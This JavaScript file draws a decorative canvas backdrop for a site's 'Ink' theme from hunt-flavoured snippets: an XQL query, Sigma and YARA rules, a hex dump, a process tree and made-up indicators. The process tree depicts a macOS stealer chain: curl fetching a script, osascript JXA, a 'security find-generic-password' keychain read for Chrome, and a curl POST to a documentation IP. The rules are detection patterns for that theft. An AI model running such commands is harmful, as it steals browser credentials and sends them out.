// The Ink look's backdrop: a faint wall of hunt-flavoured code (an XQL query, a Sigma rule, a
// YARA rule, a hex dump, and a process tree) in place of graph paper. It is decoration only:
// hidden from screen readers, drawn only in the Ink look, and still (only the globe moves). It
// fades out behind the reading column so text there stays easy to read. The indicators in it
// are made up: documentation-only addresses, example domains, and hashes of nothing.
(() => {
  'use strict';

  const root = document.documentElement;

  const SIZE = 12; // font size, in CSS pixels
  const LEADING = 20; // line height
  const COLUMN_CHARS = 58; // longest line drawn; longer ones are cut
  const GUTTER_CHARS = 4; // line numbers
  const GAP = 56; // between columns
  const STRENGTH = 0.42; // how strongly the code shows, before the fade
  const MIDDLE = 0.12; // how much of it is left behind the reading column
  const MIDDLE_NARROW = 0.06; // the same, when the reading column fills the window (phones)

  const SNIPPETS = [
    [
      '// xql: stdin JXA from a shell, the stealer pattern',
      'dataset = xdr_data',
      '| filter event_type = ENUM.PROCESS',
      '    and action_process_image_name = "osascript"',
      '    and action_process_image_command_line contains "-l JavaScript"',
      '| filter causality_actor_process_image_name in ("zsh", "bash", "sh")',
      '| fields _time, agent_hostname, actor_effective_username,',
      '    action_process_image_command_line, causality_actor_process_image_name',
      '| comp count() as runs by agent_hostname',
      '| sort desc runs',
      '| limit 100',
    ],
    [
      'title: LaunchAgent pointing at a hidden file',
      'id: 6f1c2b7e-4a39-4c1e-9b0d-2d5e8a7f3c10',
      'status: experimental',
      'logsource:',
      '    product: macos',
      '    category: file_event',
      'detection:',
      '    agent:',
      "        TargetFilename|contains: '/Library/LaunchAgents/com.apple.'",
      '    hidden:',
      "        TargetFilename|contains: '/Users/Shared/.'",
      '    condition: agent or hidden',
      'level: high',
      'tags:',
      '    - attack.persistence',
      '    - attack.t1543.001',
    ],
    [
      'rule Stealer_Keychain_Grab',
      '{',
      '    meta:',
      '        note = "teaching sample, not a real family"',
      '    strings:',
      '        $a = "security find-generic-password" ascii',
      '        $b = "Chrome Safe Storage" ascii',
      '        $c = { 6F 73 61 73 63 72 69 70 74 20 2D 6C }',
      '    condition:',
      '        uint32(0) == 0xfeedfacf and 2 of them',
      '}',
    ],
    [
      '00000000  cf fa ed fe 0c 00 00 01  00 00 00 00 02 00 00 00',
      '00000010  11 00 00 00 a8 05 00 00  85 00 20 00 00 00 00 00',
      '00000020  19 00 00 00 48 00 00 00  5f 5f 50 41 47 45 5a 45',
      '00000030  52 4f 00 00 00 00 00 00  00 00 00 00 00 00 00 00',
      '00000040  00 00 00 00 01 00 00 00  00 00 00 00 00 00 00 00',
      '00000050  2f 55 73 65 72 73 2f 53  68 61 72 65 64 2f 2e 63',
      '00000060  61 63 68 65 00 00 00 00  00 00 00 00 00 00 00 00',
    ],
    [
      '# process tree, host mac-0193',
      'launchd(1)',
      '  └─ Terminal(4410)',
      '      └─ zsh(4415)',
      '          └─ curl(4502) -fsSL hxxps://cdn-update[.]example/s',
      '          └─ osascript(4511) -l JavaScript -',
      '              └─ security(4519) find-generic-password -wa Chrome',
      '              └─ curl(4530) -X POST 203.0.113.48:8443/u',
    ],
    [
      '# indicators',
      'sha256  e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
      'domain  cdn-update[.]example',
      'ipv4    203.0.113.48',
      'ipv4    198.51.100.17',
      'path    /Users/Shared/.cache/agent',
      'plist   ~/Library/LaunchAgents/com.apple.updateservice.plist',
    ],
  ];

  // Words drawn a little stronger, and values drawn in the signal colour.
  const KEYWORDS = new Set([
    'dataset', 'filter', 'fields', 'comp', 'sort', 'limit', 'and', 'or', 'in', 'contains',
    'title:', 'logsource:', 'detection:', 'condition:', 'level:', 'tags:', 'rule', 'meta:',
    'strings:', 'condition', 'of', 'them', 'sha256', 'domain', 'ipv4', 'path', 'plist',
  ]);
  const SIGNAL = /^(?:\d{1,3}(?:\.\d{1,3}){3}(?::\d+)?\S*|[0-9a-f]{32,}|0x[0-9a-f]+|high)$/i;

  let canvas = null;
  let ctx = null;
  let colours = { ink: '#888', strong: '#aaa', signal: '#c33' };
  let queued = 0;

  function readColours() {
    const css = window.getComputedStyle(root);
    colours = {
      ink: css.getPropertyValue('--border').trim() || colours.ink,
      strong: css.getPropertyValue('--muted').trim() || colours.strong,
      signal: css.getPropertyValue('--sun').trim() || colours.signal,
    };
  }

  function mono() {
    const stack = window.getComputedStyle(root).getPropertyValue('--mono').trim();
    return `${SIZE}px ${stack || 'monospace'}`;
  }

  // The snippets one after another, with a blank line between, starting at a given one.
  function linesFrom(start) {
    const lines = [];
    for (let i = 0; i < SNIPPETS.length; i += 1) {
      lines.push(...SNIPPETS[(start + i) % SNIPPETS.length], '');
    }
    return lines;
  }

  function drawLine(text, x, y, charWidth) {
    const parts = text.slice(0, COLUMN_CHARS).split(/(\s+)/);
    const comment = /^\s*(?:\/\/|#)/.test(text);
    let at = x;
    for (const part of parts) {
      if (part.trim()) {
        if (comment) {
          ctx.fillStyle = colours.ink;
          ctx.globalAlpha = STRENGTH * 0.7;
        } else if (SIGNAL.test(part.replace(/[",;)]+$/, ''))) {
          ctx.fillStyle = colours.signal;
          ctx.globalAlpha = STRENGTH * 0.8;
        } else if (KEYWORDS.has(part)) {
          ctx.fillStyle = colours.strong;
          ctx.globalAlpha = STRENGTH * 0.6;
        } else {
          ctx.fillStyle = colours.ink;
          ctx.globalAlpha = STRENGTH;
        }
        ctx.fillText(part, at, y);
      }
      at += part.length * charWidth;
    }
  }

  // Lighten the code behind the reading column: fully there in the margins, mostly gone in
  // the middle, with soft edges.
  function fade(dpr) {
    const main = document.getElementById('main');
    if (!main) return;
    const box = main.getBoundingClientRect();
    const soft = 140;
    const w = canvas.width / dpr;
    const left = Math.max(0, box.left - soft / 2);
    const right = Math.min(w, box.right + soft / 2);
    if (right <= left) return;
    const g = ctx.createLinearGradient(left * dpr, 0, right * dpr, 0);
    const edge = Math.min(0.45, soft / Math.max(1, right - left));
    const gone = 1 - (box.width > w * 0.8 ? MIDDLE_NARROW : MIDDLE);
    g.addColorStop(0, 'rgba(0,0,0,0)');
    g.addColorStop(edge, `rgba(0,0,0,${gone})`);
    g.addColorStop(1 - edge, `rgba(0,0,0,${gone})`);
    g.addColorStop(1, 'rgba(0,0,0,0)');
    ctx.save();
    ctx.setTransform(1, 0, 0, 1, 0, 0);
    ctx.globalCompositeOperation = 'destination-out';
    ctx.globalAlpha = 1;
    ctx.fillStyle = g;
    ctx.fillRect(left * dpr, 0, (right - left) * dpr, canvas.height);
    ctx.restore();
  }

  function draw() {
    queued = 0;
    if (!canvas) return;
    const dpr = Math.min(window.devicePixelRatio || 1, 2);
    const w = window.innerWidth;
    const h = window.innerHeight;
    if (canvas.width !== Math.round(w * dpr) || canvas.height !== Math.round(h * dpr)) {
      canvas.width = Math.round(w * dpr);
      canvas.height = Math.round(h * dpr);
    }
    ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    ctx.clearRect(0, 0, w, h);
    ctx.font = mono();
    ctx.textBaseline = 'top';
    const charWidth = ctx.measureText('0').width || SIZE * 0.6;
    const columnWidth = (GUTTER_CHARS + 2 + COLUMN_CHARS) * charWidth;
    const columns = Math.max(1, Math.ceil((w + GAP) / (columnWidth + GAP)));
    const rows = Math.ceil(h / LEADING) + 1;

    for (let c = 0; c < columns; c += 1) {
      const x = 24 + c * (columnWidth + GAP);
      const lines = linesFrom(c * 2);
      const shift = (c * 7) % lines.length; // so neighbouring columns don't line up
      for (let r = 0; r < rows; r += 1) {
        const n = (r + shift) % lines.length;
        const y = 14 + r * LEADING;
        ctx.fillStyle = colours.ink;
        ctx.globalAlpha = STRENGTH * 0.5;
        ctx.fillText(String(n + 1).padStart(GUTTER_CHARS, ' '), x, y);
        drawLine(lines[n], x + (GUTTER_CHARS + 2) * charWidth, y, charWidth);
      }
    }
    ctx.globalAlpha = 1;
    fade(dpr);
    canvas.dataset.ready = 'true';
  }

  function schedule() {
    if (canvas && !queued) queued = window.requestAnimationFrame(draw);
  }

  function update() {
    const want = root.dataset.style === 'ink';
    if (want && !canvas) {
      canvas = document.createElement('canvas');
      canvas.className = 'ink-code';
      canvas.setAttribute('aria-hidden', 'true');
      document.body.prepend(canvas);
      ctx = canvas.getContext('2d');
    } else if (!want && canvas) {
      window.cancelAnimationFrame(queued);
      queued = 0;
      canvas.remove();
      canvas = null;
      ctx = null;
      return;
    }
    if (canvas) {
      readColours();
      schedule();
    }
  }

  new MutationObserver(update).observe(root, {
    attributes: true,
    attributeFilter: ['data-style', 'data-theme', 'data-palette'],
  });
  window.addEventListener('resize', schedule);
  update();
})();
